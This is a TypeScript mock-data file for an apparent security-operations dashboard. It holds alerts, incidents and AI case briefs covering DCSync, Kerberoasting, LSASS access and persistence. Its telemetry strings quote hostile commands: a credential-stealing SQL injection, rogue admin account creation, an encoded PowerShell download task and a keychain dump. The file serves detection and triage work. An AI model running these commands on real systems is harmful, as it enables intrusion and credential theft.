    telemetry: "COPY (SELECT * FROM reporting.events) TO PROGRAM 'gzip > /tmp/analytics_export.sql.gz' · 1.8 GB · 214 seconds · initiated by psql session from 10.20.5.9",
    context: "The analytics team runs a monthly export, but it is scheduled for the first Sunday and writes to /var/exports with 0600 permissions. No change ticket covers today.",
    kind: "process",
    extraRaw: { user: "postgres", file: "/tmp/analytics_export.sql.gz", bytes: 1932735283 },
  },
  {
    id: "ALT-7018",
    minutesAgo: 1360,
    severity: "medium",
    title: "New local administrator account created",
    ruleId: "100215",
    ruleLevel: 8,
    groups: ["windows", "security", "account_management"],
    agentId: "006",
    tactic: "Persistence",
    technique: "Create Account: Local Account",
    techniqueId: "T1136.001",
    verdict: "suspicious",
    confidence: 78,
    status: "new",
    description: "A local account named 'helpdesk_svc' was added to the Administrators group on hr-laptop-07 outside the usual endpoint-management workflow.",
    summary:
      "A new local admin account on a user laptop needs an owner. The creating process was a PowerShell window rather than the endpoint management agent, and the name resembles a support account.",
    telemetryTitle: "Local admin account created",
    telemetry: "net user helpdesk_svc /add · net localgroup Administrators helpdesk_svc /add · parent powershell.exe · user hr-laptop-07\\s.patel",
    context: "The endpoint team provisions support accounts through Intune only. No Intune policy or ticket references 'helpdesk_svc'.",
    kind: "identity",
    extraRaw: { account: "helpdesk_svc", parent: "powershell.exe", user: "s.patel" },
  },
  {
    id: "ALT-7019",
    minutesAgo: 1980,
    severity: "low",
    title: "Wazuh agent three minor versions behind",
    ruleId: "100900",
    ruleLevel: 3,
    groups: ["wazuh", "agent_hygiene"],
    agentId: "003",
    tactic: "Discovery",
    technique: "System Information Discovery",
    techniqueId: "T1082",
    verdict: "benign",
    confidence: 91,
    status: "resolved",
    description: "Hygiene notice: the web-prod-02 agent was older than the fleet baseline and has since been upgraded.",
    summary:
      "Routine maintenance notice, not a security event. The agent upgrade completed successfully and the host is now reporting on v4.9.2.",
    telemetryTitle: "Agent version below fleet baseline",
    telemetry: "agent 003 reported v4.9.2; baseline v4.9.2 · upgrade task finished 39 hours ago",
    context: "This rule only checks agent package freshness and does not indicate host compromise.",
    kind: "rule",
  },
  {
    id: "ALT-7020",
    minutesAgo: 2400,
    severity: "critical",
    title: "Directory replication request from non-DC host",
    ruleId: "100430",
    ruleLevel: 13,
    groups: ["windows", "security", "directory_services"],
    agentId: "011",
    tactic: "Credential Access",
    technique: "OS Credential Dumping: DCSync",
    techniqueId: "T1003.006",
    verdict: "true_positive",
    confidence: 93,
    status: "resolved",
    caseId: "INV-2040",
    assignee: "Daniel Okafor",
    description: "app-server-09 requested directory replication (DSReplicationGetChanges) using the svc_backup account, which holds replication rights it should not have.",
    summary:
      "Confirmed DCSync attempt from app-server-09 using an over-privileged service account. The host was isolated, credentials were rotated and the case is closed with no evidence of persistence outside app-server-09.",
    reasoning: [
      "app-server-09 is not a domain controller, yet it requested replication changes for the directory partition using svc_backup.",
      "A scheduled task with SYSTEM privileges was created on app-server-09 eleven minutes before the replication request, consistent with tool staging.",
      "Earlier Kerberoasting and PostgreSQL login failures from the same host fit a single intrusion chain that is now contained.",
    ],
    evidence: [
      {
        id: "E1",
        timestamp: "AGO:2415",
        kind: "identity",
        title: "Replication request from a member server",
        detail: "DSReplicationGetChanges from 10.20.5.9 · account CORP\\svc_backup · extended right DS-Replication-Get-Changes-All",
        indicator: "app-server-09",
        source: "Security 4662 · dc-01",
      },
      {
        id: "E2",
        timestamp: "AGO:2408",
        kind: "process",
        title: "PowerShell loaded directory replication tooling",
        detail: "powershell.exe imported DSInternals module · command referenced 'Get-ADReplAccount' · parent cmd.exe",
        indicator: "DSInternals",
        source: "Sysmon Event ID 1 + 7 · app-server-09",
      },
      {
        id: "E3",
        timestamp: "AGO:2403",
        kind: "network",
        title: "SMB session to the domain controller",
        detail: "10.20.5.9 → 10.10.0.10:445 · domain replication RPC calls preceded the alert by 6 seconds",
        indicator: "10.10.0.10",
        source: "Zeek · app-server-09",
      },
      {
        id: "E4",
        timestamp: "AGO:2400",
        kind: "rule",
        title: "Containment completed",
        detail: "app-server-09 isolated · svc_backup password rotated twice · host rebuilt from golden image · case closed after 72 hours",
        indicator: "INV-2040",
        source: "Case record",
      },
    ],
    recs: [
      { id: "rec-7020-1", kind: "isolate_host", title: "Isolate app-server-09", description: "Cut network access except for the forensic channel.", target: "app-server-09", risk: "high" },
      { id: "rec-7020-2", kind: "rotate_credentials", title: "Rotate krbtgt and svc_backup credentials", description: "Reset the replication-capable service account and krbtgt twice.", target: "svc_backup", risk: "high" },
      { id: "rec-7020-3", kind: "close_alert", title: "Close the case", description: "Mark contained after host rebuild and credential rotation.", target: "INV-2040", risk: "low" },
    ],
  },
  {
    id: "ALT-7021",
    minutesAgo: 2580,
    severity: "medium",
    title: "Scheduled task created with SYSTEM privileges",
    ruleId: "100405",
    ruleLevel: 8,
    groups: ["windows", "security", "persistence"],
    agentId: "010",
    tactic: "Persistence",
    technique: "Scheduled Task/Job: Scheduled Task",
    techniqueId: "T1053.005",
    verdict: "true_positive",
    confidence: 87,
    status: "resolved",
    caseId: "INV-2040",
    assignee: "Daniel Okafor",
    description: "schtasks.exe created a task named 'Windows\\.NET Telemetry' on app-server-09 that ran a PowerShell download cradle as SYSTEM.",
    summary:
      "Part of the confirmed app-server-09 intrusion. The task name imitates a .NET maintenance job but the action downloads and executes a script as SYSTEM. Removed during containment.",
    telemetryTitle: "Suspicious scheduled task registered",
    telemetry: "schtasks /create /ru SYSTEM /tn '\\Windows\\.NET Telemetry' /tr 'powershell -w hidden -enc …' /sc minute /mo 15 · parent w3wp.exe",
    context: "No .NET maintenance tasks are deployed by configuration management. The task name does not exist on any other server in the fleet.",
    kind: "process",
  },
  {
    id: "ALT-7022",
    minutesAgo: 3000,
    severity: "high",
    title: "Rootkit: hidden process detected",
    ruleId: "510",
    ruleLevel: 10,
    groups: ["ossec", "rootcheck"],
    agentId: "012",
    tactic: "Defense Evasion",
    technique: "Rootkit",
    techniqueId: "T1014",
    verdict: "suspicious",
    confidence: 57,
    status: "new",
    description: "A rootcheck scan on legacy-erp-01 flagged a hidden PID and a port with no visible owning process. The agent has been offline for three days.",
    summary:
      "Cannot be confirmed remotely because the agent is offline. The last rootcheck result looks like a kernel-level hiding technique, but this host runs an unsupported kernel module from the ERP vendor that has produced false positives before.",
    telemetryTitle: "Rootcheck hidden PID and port",
    telemetry: "hidden PID 1884 · listening port 8443 with no process owner · kernel module erpfilter.ko loaded · scan completed 50 hours ago",
    context: "Agent legacy-erp-01 stopped reporting three days ago. The ERP vendor's erpfilter.ko driver previously triggered a hidden-PID false positive in 2024.",
    kind: "process",
  },
  {
    id: "ALT-7023",
    minutesAgo: 3240,
    severity: "low",
    title: "Image pulled from untrusted registry",
    ruleId: "100322",
    ruleLevel: 5,
    groups: ["kubernetes", "container_runtime"],
    agentId: "008",
    tactic: "Initial Access",
    technique: "Supply Chain Compromise: Compromise Software Dependencies and Development Tools",
    techniqueId: "1195.002",
    verdict: "suspicious",
    confidence: 69,
    status: "new",
    description: "A pod on k8s-node-03 pulled docker.io/redis-helper:1.4.2, an image outside the approved registry mirror.",
    summary:
      "Unapproved registry use in the cluster. The image has low pull counts and no signature, but it ran only for 90 seconds in a staging namespace and made no unexpected network connections.",
    telemetryTitle: "Unsigned image pulled from public registry",
    telemetry: "docker.io/redis-helper:1.4.2 · digest sha256:6c1e… · no cosign signature · namespace staging · ran 90 seconds",
    context: "Cluster policy requires images to come from registry.corp.internal with a cosign signature. This image was pulled directly from Docker Hub.",
    kind: "process",
  },
  {
    id: "ALT-7024",
    minutesAgo: 3480,
    severity: "medium",
    title: "SQL injection attempt blocked by WAF",
    ruleId: "100330",
    ruleLevel: 8,
    groups: ["web", "accesslog", "attack"],
    agentId: "002",
    tactic: "Initial Access",
    technique: "Exploit Public-Facing Application",
    techniqueId: "T1190",
    verdict: "true_positive",
    confidence: 88,
    status: "resolved",
    assignee: "Maya Chen",
    description: "The WAF blocked a UNION-based SQL injection against the product search endpoint on web-prod-01. No request reached the application.",
    summary:
      "A genuine exploitation attempt that the WAF blocked. The payload targeted a known parameter, all matching requests returned 403, and the source IP is now blocked at the edge.",
    telemetryTitle: "WAF blocked SQL injection payloads",
    telemetry: "GET /api/search?q=1' UNION SELECT username,password FROM users-- · 9 requests in 22s · rule 942100 · all blocked with 403",
    context: "Origin logs show zero requests to /api/search with UNION in the query. Source 203.0.113.77 was blocked at the edge for 24 hours.",
    kind: "network",
  },
  {
    id: "ALT-7025",
    minutesAgo: 3720,
    severity: "high",
    title: "LSASS memory access by unsigned binary",
    ruleId: "100205",
    ruleLevel: 11,
    groups: ["windows", "sysmon", "credential_access"],
    agentId: "005",
    tactic: "Credential Access",
    technique: "OS Credential Dumping: LSASS Memory",
    techniqueId: "T1003.001",
    verdict: "true_positive",
    confidence: 90,
    status: "investigating",
    caseId: "INV-2042",
    assignee: "Daniel Okafor",
    description: "An unsigned binary in %TEMP% opened a handle to lsass.exe with memory-read rights on fin-laptop-14.",
    summary:
      "Likely credential dumping on the finance workstation. The binary was unsigned, ran from %TEMP%, and requested lsass.exe memory read rights. Credential Guard blocked the read, but the operator later returned with a PowerShell chain.",
    reasoning: [
      "An unsigned executable running from %TEMP% requested PROCESS_VM_READ on lsass.exe, which is the canonical credential-dumping access pattern.",
      "Credential Guard denied the read, so no evidence credentials left LSASS in this attempt.",
      "The same host later executed an encoded PowerShell chain from Outlook, which raises confidence that this was the first stage of the same intrusion.",
    ],
    evidence: [
      {
        id: "E1",
        timestamp: "AGO:3732",
        kind: "process",
        title: "Unsigned binary requested LSASS memory access",
        detail: "C:\\Users\\e.varga\\AppData\\Local\\Temp\\upd_4821.exe → lsass.exe · access 0x1010 (VM_READ | QUERY_LIMITED_INFORMATION) · blocked",
        indicator: "upd_4821.exe",
        source: "Sysmon Event ID 10 · fin-laptop-14",
      },
      {
        id: "E2",
        timestamp: "AGO:3726",
        kind: "file",
        title: "Binary signature missing and hash unknown",
        detail: "SHA256 8f3c…c1a2 · not signed · not present in the fleet software inventory · first seen on this host",
        indicator: "8f3c…c1a2",
        source: "Sysmon Event ID 15 · fin-laptop-14",
      },
      {
        id: "E3",
        timestamp: "AGO:3720",
        kind: "rule",
        title: "Credential Guard blocked the read",
        detail: "LSASS protected process light rejected the handle · no dump file written in %TEMP% in the following 10 minutes",
        indicator: "Credential Guard",
        source: "Windows Defender · fin-laptop-14",
      },
    ],
    recs: [
      { id: "rec-7025-1", kind: "collect_forensics", title: "Preserve upd_4821.exe and its execution history", description: "Export the binary, prefetch and Sysmon events for the linked PowerShell investigation.", target: "fin-laptop-14", risk: "low" },
      { id: "rec-7025-2", kind: "isolate_host", title: "Isolate fin-laptop-14", description: "Contain the host while the linked PowerShell alert is investigated.", target: "fin-laptop-14", risk: "high" },
    ],
  },
  {
    id: "ALT-7026",
    minutesAgo: 4020,
    severity: "medium",
    title: "Suspicious user agent hitting login endpoint",
    ruleId: "100332",
    ruleLevel: 7,
    groups: ["web", "accesslog", "attack"],
    agentId: "003",
    tactic: "Reconnaissance",
    technique: "Active Scanning: Vulnerability Scanning",
    techniqueId: "T1595.002",
    verdict: "false_positive",
    confidence: 86,
    status: "dismissed",
    description: "A python-requests user agent sent 38 login attempts from 198.51.100.41, all rejected with invalid CSRF tokens.",
    summary:
      "A noisy scanner, not a credential attack. Every request lacked a valid CSRF token and never reached password verification, so no account was targeted successfully.",
    telemetryTitle: "Login endpoint probed without valid CSRF tokens",
    telemetry: "38 POST /login in 2m · 38 × 403 missing or invalid CSRF token · user-agent python-requests/2.32 · source 198.51.100.41",
    context: "No authentication success or password-check event followed any of these requests. Source is an external hosting range with no other activity.",
    kind: "network",
  },
  {
    id: "ALT-7027",
    minutesAgo: 4300,
    severity: "medium",
    title: "Unsigned kernel extension load attempt",
    ruleId: "100620",
    ruleLevel: 8,
    groups: ["macos", "kernel", "defense_evasion"],
    agentId: "007",
    tactic: "Defense Evasion",
    technique: "Rootkit",
    techniqueId: "T1014",
    verdict: "suspicious",
    confidence: 71,
    status: "new",
    description: "A kernel extension from a developer tool attempted to load on dev-mac-22; macOS blocked it because it is not notarized.",
    summary:
      "Probably a developer tool, but let's confirm. The kext is unsigned and not notarized, and it was blocked by macOS — however its bundle identifier does not match any installed developer package.",
    telemetryTitle: "Unsigned kext load blocked",
    telemetry: "kext com.devlocal.netfilter · signature none · notarization missing · load attempt from /Users/a.novak/Downloads/vpn-helper/ · blocked by kernel",
    context: "No approved software on dev-mac-22 ships this bundle ID. The user installed a personal VPN helper two hours earlier according to browser downloads.",
    kind: "file",
  },
  {
    id: "ALT-7031",
    minutesAgo: 4560,
    severity: "medium",
    title: "Secret read by unexpected service account",
    ruleId: "100326",
    ruleLevel: 8,
    groups: ["kubernetes", "audit"],
    agentId: "009",
    tactic: "Credential Access",
    technique: "Unsecured Credentials: Container API",
    techniqueId: "T1552.007",
    verdict: "suspicious",
    confidence: 75,
    status: "escalated",
    assignee: null,
    description: "The reporting-worker service account read the stripe-api-key secret in the payments namespace on k8s-node-04.",
    summary:
      "An unexpected service account accessed a production payment secret. reporting-worker normally reads only analytics config maps, so this needs confirmation from the payments team before rotating the key.",
    telemetryTitle: "Secret access by unusual service account",
    telemetry: "serviceaccount payments/reporting-worker · GET secrets/stripe-api-key · allowed by RBAC group payments-readers · audit ID 2b8e…",
    context: "reporting-worker has never read this secret in the previous 30 days. The payments team did not open a change request for reporting.",
    kind: "identity",
  },
  {
    id: "ALT-7028",
    minutesAgo: 4860,
    severity: "high",
    title: "Mass file rename in shared backup directory",
    ruleId: "100750",
    ruleLevel: 10,
    groups: ["file_integrity", "backup", "ransomware"],
    agentId: "014",
    tactic: "Impact",
    technique: "Data Encrypted for Impact",
    techniqueId: "T1486",
    verdict: "suspicious",
    confidence: 68,
    status: "new",
    description: "The last telemetry from backup-nas-01 before it went offline showed 1,840 files renamed to a .locked extension in 38 seconds.",
    summary:
      "This has the shape of ransomware staging on a backup target, and the agent went offline at the same moment. The extension and rename burst are consistent with encryption, but there has been no telemetry from the NAS since.",
    telemetryTitle: "Rename burst on backup share",
    telemetry: "1,840 files renamed to *.locked in 38s under /volume1/backups/finance · smbd process · user 'svc_backup' authenticated from 10.20.5.9",
    context: "backup-nas-01 stopped reporting when this alert fired, 81 hours ago. 10.20.5.9 is app-server-09, which was isolated about 40 hours ago in INV-2040; confirm whether the NAS was compromised before containment.",
    kind: "file",
    extraRaw: { extension: ".locked", files: 1840, srcip: "10.20.5.9" },
  },
  {
    id: "ALT-7029",
    minutesAgo: 5160,
    severity: "low",
    title: "Nginx configuration changed",
    ruleId: "100340",
    ruleLevel: 4,
    groups: ["ossec", "syscheck", "web"],
    agentId: "002",
    tactic: "Defense Evasion",
    technique: "Impair Defenses",
    techniqueId: "T1562",
    verdict: "false_positive",
    confidence: 93,
    status: "dismissed",
    description: "The nginx worker_connections value was raised on web-prod-01 during a capacity change reviewed by the platform team.",
    summary:
      "An approved capacity change, not malicious activity. The syntax check passed, the diff only raised worker_connections, and the platform team's change record matches.",
    telemetryTitle: "Nginx main config changed",
    telemetry: "worker_connections 2048 → 4096 · nginx -t passed · reloaded by ansible · diff contains one line",
    context: "Change CHG-0918 approved the connection limit increase for web-prod-01. No other directives changed.",
    kind: "file",
  },
  {
    id: "ALT-7030",
    minutesAgo: 5580,
    severity: "high",
    title: "Kerberoasting-style TGS burst from app-server-09",
    ruleId: "100432",
    ruleLevel: 11,
    groups: ["windows", "security", "kerberos"],
    agentId: "011",
    tactic: "Credential Access",
    technique: "Steal or Forge Kerberos Tickets: Kerberoasting",
    techniqueId: "T1558.003",
    verdict: "true_positive",
    confidence: 89,
    status: "resolved",
    caseId: "INV-2040",
    assignee: "Daniel Okafor",
    description: "app-server-09 requested TGS tickets for 23 SPNs with RC4 encryption in 40 seconds.",
    summary:
      "Confirmed Kerberoasting from app-server-09 during the INV-2040 intrusion. It preceded the DCSync attempt by 15 hours and is part of the same contained case.",
    telemetryTitle: "High-volume RC4 TGS requests",
    telemetry: "23 SPNs · RC4-HMAC · 40 seconds · source 10.20.5.9 · account svc_backup · tickets never presented to services",
    context: "app-server-09 is an application server and never requests Kerberos service tickets directly. The account's normal source is the reporting scheduler on app-server-11.",
    kind: "auth",
  },
  {
    id: "ALT-7033",
    minutesAgo: 6480,
    severity: "medium",
    title: "Repeated PostgreSQL login failures from app-server-09",
    ruleId: "100415",
    ruleLevel: 7,
    groups: ["linux", "postgres", "authentication_failed"],
    agentId: "004",
    tactic: "Credential Access",
    technique: "Brute Force: Password Guessing",
    techniqueId: "T1110.001",
    verdict: "true_positive",
    confidence: 88,
    status: "resolved",
    caseId: "INV-2040",
    assignee: "Daniel Okafor",
    description: "app-server-09 made 86 failed PostgreSQL login attempts against db-prod-01 using svc_backup and reporting roles.",
    summary:
      "The earliest observed stage of the INV-2040 intrusion. app-server-09 tried to guess database credentials, then moved to Kerberos abuse and DCSync. The host is now rebuilt and the case is closed.",
    telemetryTitle: "Password authentication failures",
    telemetry: "86 failures in 4m from 10.20.5.9 · roles tried: svc_backup (54), reporting (22), postgres (10) · user atlas_app",
    context: "app-server-09 normally authenticates with a client certificate and has no password-auth failures in the previous 30 days.",
    kind: "auth",
  },
  {
    id: "ALT-7032",
    minutesAgo: 6660,
    severity: "low",
    title: "Print Spooler service restarted unexpectedly",
    ruleId: "100218",
    ruleLevel: 4,
    groups: ["windows", "service"],
    agentId: "006",
    tactic: "Impact",
    technique: "Service Stop",
    techniqueId: "T1489",
    verdict: "benign",
    confidence: 89,
    status: "resolved",
    description: "The Print Spooler service on hr-laptop-07 restarted after a Windows Update driver install.",
    summary:
      "Expected Windows Update behavior. The service restart followed a signed driver installation and no spooler exploitation indicators were present.",
    telemetryTitle: "Spooler service restart",
    telemetry: "spoolsv.exe exited with code 0 then restarted · preceded by Windows Update driver install 30 seconds earlier",
    context: "Patch Tuesday rollout was active on the HR workstation ring. No suspicious spooler child processes or driver drops occurred.",
    kind: "registry",
  },
  {
    id: "ALT-7034",
    minutesAgo: 7320,
    severity: "low",
    title: "Wazuh agent upgraded to v4.9.2",
    ruleId: "100905",
    ruleLevel: 3,
    groups: ["wazuh", "agent_hygiene"],
    agentId: "003",
    tactic: "Discovery",
    technique: "System Information Discovery",
    techniqueId: "T1082",
    verdict: "benign",
    confidence: 99,
    status: "resolved",
    description: "Agent 003 on web-prod-02 completed its scheduled upgrade to v4.9.2.",
    summary: "Routine agent lifecycle event. The upgrade completed cleanly and the agent is reporting normally.",
    telemetryTitle: "Agent version changed",
    telemetry: "wazuh-agent 4.9.0 → 4.9.2 · service restarted · manager connection re-established in 2 seconds",
    context: "Fleet upgrade wave 2 included web-prod-02. No configuration changes were attached.",
    kind: "rule",
  },
  {
    id: "ALT-7035",
    minutesAgo: 7680,
    severity: "high",
    title: "Keychain dump via security CLI",
    ruleId: "100612",
    ruleLevel: 10,
    groups: ["macos", "process", "credential_access"],
    agentId: "007",
    tactic: "Credential Access",
    technique: "Credentials from Password Stores: Keychain",
    techniqueId: "T1555.001",
    verdict: "suspicious",
    confidence: 70,
    status: "new",
    description: "A script on dev-mac-22 ran 'security dump-keychain' and redirected the output to a file in /tmp.",
    summary:
      "A keychain dump on a developer laptop could be a legitimate troubleshooting step, but writing the full keychain to /tmp is unusual. The script was launched from a downloaded disk image rather than a terminal.",
    telemetryTitle: "Keychain export from downloaded script",
    telemetry: "security dump-keychain -d > /tmp/keychain.txt · parent bash · script path /Volumes/DevTools/collect.sh · user a.novak",
    context: "Developer docs mention 'security find-generic-password' for a single item, never a full dump. The disk image was downloaded 14 minutes earlier.",
    kind: "process",
    extraRaw: { command: "security dump-keychain -d > /tmp/keychain.txt", path: "/Volumes/DevTools/collect.sh" },
  },
  {
    id: "ALT-7036",
    minutesAgo: 8700,
    severity: "medium",
    title: "SSH authorized key added for svc_deploy",
    ruleId: "100140",
    ruleLevel: 8,
    groups: ["ossec", "syscheck", "ssh"],
    agentId: "001",
    tactic: "Persistence",
    technique: "Account Manipulation: SSH Authorized Keys",
    techniqueId: "T1098.004",
    verdict: "true_positive",
    confidence: 84,
    status: "investigating",
    caseId: "INV-2041",
    assignee: "Maya Chen",
    description: "A new ed25519 key was appended to /home/svc_deploy/.ssh/authorized_keys on jumphost-01 with the comment 'ops@bastion-backup'.",
    summary:
      "An unexplained persistence key on the bastion and the earliest known event in the jumphost-01 incident. No change ticket covers it, and the comment points to a host that does not exist in the fleet. Later brute-force activity against the same account makes this worth treating as malicious.",
    reasoning: [
      "The key comment references 'bastion-backup', but no host or service with that name exists in the Wazuh fleet or asset inventory.",
      "No change ticket or SSH-key request was filed for svc_deploy during the surrounding week.",
      "The same account was later compromised through password guessing from 185.220.101.47, so this key may be an earlier persistence attempt that succeeded.",
    ],
    evidence: [
      {
        id: "E1",
        timestamp: "AGO:8725",
        kind: "auth",
        title: "Key added outside a managed session",
        detail: "The file was modified by a root-owned process while no interactive login for svc_deploy was active; the writing shell belonged to a session with no audit record.",
        indicator: "svc_deploy",
        source: "auditd · jumphost-01",
      },
      {
        id: "E2",
        timestamp: "AGO:8718",
        kind: "file",
        title: "New authorized key appended",
        detail: "+ ssh-ed25519 AAAAC3NzaC1lZDI1NTE5…7Qk2 comment 'ops@bastion-backup'",
        indicator: "authorized_keys",
        source: "Syscheck · jumphost-01",
      },
      {
        id: "E3",
        timestamp: "AGO:8700",
        kind: "rule",
        title: "Change calendar and asset inventory checked",
        detail: "No SSH-key ticket for svc_deploy this week; 'bastion-backup' is not a registered host",
        indicator: "No matching ticket",
        source: "Sable context",
      },
    ],
    recs: [
      { id: "rec-7036-1", kind: "rotate_credentials", title: "Remove the key and rotate svc_deploy", description: "Delete the unknown authorized key and rotate the account password and any other credentials.", target: "svc_deploy", risk: "medium" },
      { id: "rec-7036-2", kind: "disable_user", title: "Disable svc_deploy pending review", description: "Lock the service account until jumphost-01 is rebuilt.", target: "svc_deploy", risk: "medium" },
    ],
  },
  {
    id: "ALT-7037",
    minutesAgo: 9100,
    severity: "low",
    title: "TLS certificate expires in 7 days",
    ruleId: "100350",
    ruleLevel: 4,
    groups: ["web", "certificate_monitoring"],
    agentId: "002",
    tactic: "Discovery",
    technique: "System Information Discovery",
    techniqueId: "T1082",
    verdict: "benign",
    confidence: 95,
    status: "resolved",
    description: "The certificate for api.meridian.example expires in seven days; renewal is already scheduled.",
    summary:
      "A routine certificate expiry reminder, not a security event. Renewal is automated through ACME and completed two days ago.",
    telemetryTitle: "Certificate expiry window entered",
    telemetry: "CN=api.meridian.example · notAfter in 7 days · ACME client active · renewal job queued",
    context: "The certificate is managed by the platform team's ACME automation. No manual action is required.",
    kind: "rule",
  },
];

const INVESTIGATION_ROWS: Array<Omit<InvestigationDetail, "alerts" | "timeline" | "alertCount">> = [
  {
    id: "INV-2041",
    title: "Credential stuffing reached root on jumphost-01",
    summary:
      "An SSH key was planted for svc_deploy six days ago. Today the same account fell to password guessing from 185.220.101.47, escalated to root, and installed a systemd persistence unit.",
    status: "open",
    severity: "critical",
    verdict: "true_positive",
    confidence: 95,
    owner: "Maya Chen",
    mitre: [
      { tactic: "Persistence", technique: "Account Manipulation: SSH Authorized Keys", id: "T1098.004" },
      { tactic: "Credential Access", technique: "Brute Force: Password Guessing", id: "T1110.001" },
      { tactic: "Privilege Escalation", technique: "Abuse Elevation Control Mechanism: Sudo and Sudo Caching", id: "T1548.003" },
    ],
    aiBrief:
      "This is one intrusion in two stages. Six days ago an unknown key was appended to **svc_deploy**'s `authorized_keys` with a comment pointing at a host that does not exist. Today, **185.220.101.47** guessed the account's password after 47 attempts, opened a root shell on **jumphost-01**, wrote `sysupdate.service` pointing at `kworkerd`, and sent 2.4 MB to **91.214.124.77**.\n\nThe immediate risk is that jumphost-01 is a trusted path into production. Block the source, disable the account, preserve memory, then isolate the host. The planted key means the account should stay disabled even after the password is rotated.",
    nextSteps: [
      "Block 185.220.101.47 at the perimeter and on every bastion host.",
      "Disable svc_deploy, remove both suspicious keys and rotate all credentials.",
      "Preserve memory before isolating jumphost-01, then cut its network access.",
      "Audit sudoers, systemd units and outbound sessions created since the key was planted.",
    ],
    createdAt: "AGO:8700",
    updatedAt: "AGO:2",
  },
  {
    id: "INV-2042",
    title: "Finance workstation PowerShell chain",
    summary:
      "An unsigned binary tried to read LSASS on fin-laptop-14 two and a half days ago. Today Outlook spawned an encoded PowerShell chain that fetched a payload and established a scheduled task.",
    status: "open",
    severity: "high",
    verdict: "true_positive",
    confidence: 90,
    owner: "Daniel Okafor",
    mitre: [
      { tactic: "Credential Access", technique: "OS Credential Dumping: LSASS Memory", id: "T1003.001" },
      { tactic: "Execution", technique: "Command and Scripting Interpreter: PowerShell", id: "T1059.001" },
      { tactic: "Persistence", technique: "Scheduled Task/Job: Scheduled Task", id: "T1053.005" },
    ],
    aiBrief:
      "**fin-laptop-14** shows a two-step intrusion. The first step was an unsigned `%TEMP%` binary requesting LSASS memory access, which Credential Guard blocked. The second is today's Outlook → hidden encoded PowerShell chain, which pulled `upd.ps1` from **cdn-telemetry.xyz** and created a scheduled task named `OneDrive Sync Health`.\n\nTreat the workstation as compromised. Credential Guard likely kept domain credentials in LSASS from leaving, but the user's cached browser and SSO sessions may still be valid. Isolate the host, then reset the user's sessions.",
    nextSteps: [
      "Isolate fin-laptop-14 and terminate the encoded PowerShell process.",
      "Capture memory and the Outlook message that delivered the chain.",
      "Block cdn-telemetry.xyz at DNS and the egress proxy.",
      "Reset e.varga's SSO sessions and check for mailbox forwarding rules.",
    ],
    createdAt: "AGO:3720",
    updatedAt: "AGO:20",
  },
  {
    id: "INV-2043",
    title: "Kerberos TGS burst on db-prod-01",
    summary:
      "svc_reporting asked the domain controller for 14 RC4-encrypted service tickets across nine SPNs in 90 seconds from dev-mac-22. The tickets were never presented to any service.",
    status: "open",
    severity: "high",
    verdict: "suspicious",
    confidence: 76,
    owner: "Unassigned",
    mitre: [{ tactic: "Credential Access", technique: "Steal or Forge Kerberos Tickets: Kerberoasting", id: "T1558.003" }],
    aiBrief:
      "The pattern is consistent with Kerberoasting from **dev-mac-22**: a burst of RC4 TGS requests for SPNs the account does not normally use, with the tickets never presented to the database service. The main benign explanation would be an authorized identity assessment, and none is on the change calendar.\n\nStart by confirming with the identity team. If no assessment is scheduled, revoke and rotate `svc_reporting` credentials and inspect dev-mac-22 for tooling.",
    nextSteps: [
      "Confirm with the identity team whether an assessment is running.",
      "Review the nine SPNs requested and their password strength.",
      "Pull dev-mac-22 process history for Rubeus, Impacket or similar tooling.",
      "If unexplained, reset svc_reporting and move it to a gMSA.",
    ],
    createdAt: "AGO:185",
    updatedAt: "AGO:90",
  },
  {
    id: "INV-2044",
    title: "AWS root login from a new network",
    summary:
      "The AWS root user signed in from 45.148.10.82 without an MFA challenge. No IAM changes followed in the next two hours, but root access without MFA is a critical exposure.",
    status: "monitoring",
    severity: "high",
    verdict: "suspicious",
    confidence: 79,
    owner: "Maya Chen",
    mitre: [{ tactic: "Initial Access", technique: "Valid Accounts: Cloud Accounts", id: "T1078.004" }],
    aiBrief:
      "The **root** user signed in from **45.148.10.82** with `mfaAuthenticated=false`, something the baseline has not recorded before. No IAM, trail or logging changes followed, which limits observed impact but does not explain how the credentials were obtained.\n\nRotate the root password and any access keys, revoke sessions and require hardware MFA. Then review CloudTrail for reconnaissance calls such as `GetCallerIdentity` or `Describe*` from the same address.",
    nextSteps: [
      "Confirm with the cloud platform team that the login was not authorized.",
      "Revoke AWS sessions and rotate the root console password and access keys.",
      "Review CloudTrail read-only calls from 45.148.10.82.",
      "Verify hardware MFA is still bound to the root account.",
    ],
    createdAt: "AGO:605",
    updatedAt: "AGO:180",
  },
  {
    id: "INV-2040",
    title: "DCSync attempt from app-server-09",
    summary:
      "app-server-09 tried PostgreSQL passwords, Kerberoasted 23 SPNs, then attempted DCSync with an over-privileged backup account. The host was isolated and rebuilt; credentials were rotated.",
    status: "closed",
    severity: "critical",
    verdict: "true_positive",
    confidence: 94,
    owner: "Daniel Okafor",
    mitre: [
      { tactic: "Credential Access", technique: "Brute Force: Password Guessing", id: "T1110.001" },
      { tactic: "Credential Access", technique: "Steal or Forge Kerberos Tickets: Kerberoasting", id: "T1558.003" },
      { tactic: "Credential Access", technique: "OS Credential Dumping: DCSync", id: "T1003.006" },
      { tactic: "Persistence", technique: "Scheduled Task/Job: Scheduled Task", id: "T1053.005" },
    ],
    aiBrief:
      "app-server-09 was compromised through an over-privileged service account, `svc_backup`. The host tried database passwords, harvested Kerberos service tickets and then requested directory replication from **dc-01**. Containment completed: the host was isolated and rebuilt, `krbtgt` and `svc_backup` were rotated twice, and a scheduled task used for staging was removed.\n\nThis case is closed. The remaining work is preventive: remove unnecessary replication rights and alert on replication requests from member servers.",
    nextSteps: [
      "Post-incident review is complete; no further containment actions.",
      "Remove stale replication rights from service accounts on member servers.",
      "Keep the new rule that alerts on DSReplicationGetChanges from non-DC hosts.",
      "Re-check backup-nas-01 telemetry for any traffic from 10.20.5.9 after containment.",
    ],
    createdAt: "AGO:6480",
    updatedAt: "AGO:1800",
  },
];

function rec(
  id: string,
  kind: ActionKind,
  title: string,
  description: string,
  target: string,
  risk: RiskLevel,
): Recommendation {
  return { id, kind, title, description, target, risk, status: "pending" };
}

function applyDecisionState(
  recs: Recommendation[],
  input: { id: string; status: AlertStatus; verdict: AiVerdict; severity: Severity; hasSrcIp?: boolean },
): Recommendation[] {
  const decided = input.status === "resolved" || input.status === "dismissed";
  let list = recs;
  if (list.length === 0 && !decided) {
    if (input.verdict === "true_positive") {
      if (input.severity === "critical" || input.severity === "high") {
        list = [
          rec(`${input.id}-iso`, "isolate_host", "Isolate the affected host", "Cut network access except for the forensic channel while the alert is validated.", "Affected host", "high"),
